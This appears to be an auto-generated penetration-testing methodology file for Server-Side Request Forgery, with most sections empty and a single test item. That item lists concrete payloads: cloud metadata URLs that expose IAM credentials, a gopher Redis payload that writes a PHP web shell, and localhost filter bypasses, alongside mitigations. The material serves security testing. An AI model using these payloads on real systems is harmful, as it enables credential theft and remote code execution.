# Methodology — Server-Side Request Forgery

> Derived from 1 verified items. Regenerate with `python -m wks.methodgen --class ssrf --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** The server fetches a URL influenced by the attacker, crossing a trust boundary into networks the attacker cannot reach directly.

**References.** CWE-918 · A10:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Reconnaissance signals

_No verified signal items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**SSRF to RCE: Server-Side Request Forgery chaining to cloud metadata, internal services, and RCE via Redis, Elasticsearch, etc.**

SSRF to RCE chains: (1) Cloud metadata: http://169.254.169.254/latest/meta-data/iam/security-credentials/ (AWS), http://metadata.google.internal (GCP), http://169.254.169.254/metadata/instance (Azure); (2) Redis: gopher://redis:6379/_*1%0d%0a$4%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$5%0d%0a<?php%20system($_GET[c]);?>, then config set dir /var/www/html; config set dbfilename shell.php; save; (3) Elasticsearch: script execution via _search with painless script; (4) Memcached: set command injection; (5) FastCGI: FCGI protocol to PHP-FPM for RCE; (6) Docker API: /containers/create with malicious command; (7) Kubernetes API: pod exec, container creation; (8) Internal admin panels: /actuator/env, /actuator/restart (Spring Boot). Bypass: localhost variants (127.0.0.1, 0.0.0.0, [::1], 127.1, 2130706433), DNS rebinding, URL encoding, redirect chains. Detection: test cloud metadata, test internal service protocols (gopher, dict, redis), test bypasses. Tools: SSRFmap, Gopherus, ssrf nuclei templates. Mitigation: Deny internal IPs, allowlist destinations, no raw URL fetch, network segmentation, metadata service IMDSv2.

- *Disproof:* Deny internal IPs, allowlist destinations, no raw URL fetch, network segmentation, IMDSv2
- *Evidence:* high_confidence — [cloud-metadata-ssrf](local://cloud-metadata-ssrf); [gopherus-tool](local://gopherus-tool); [owasp-ssrf](local://owasp-ssrf)

## Validation

_No verified validation items yet._ Derived from evidence only, so this section is empty rather than plausible.


## False-positive rejection

_No verified fp_rule items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Known bypasses

_No verified bypass items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Chaining

_No verified chain_link items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Reconnaissance signals, Validation, False-positive rejection, Known bypasses, Chaining, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
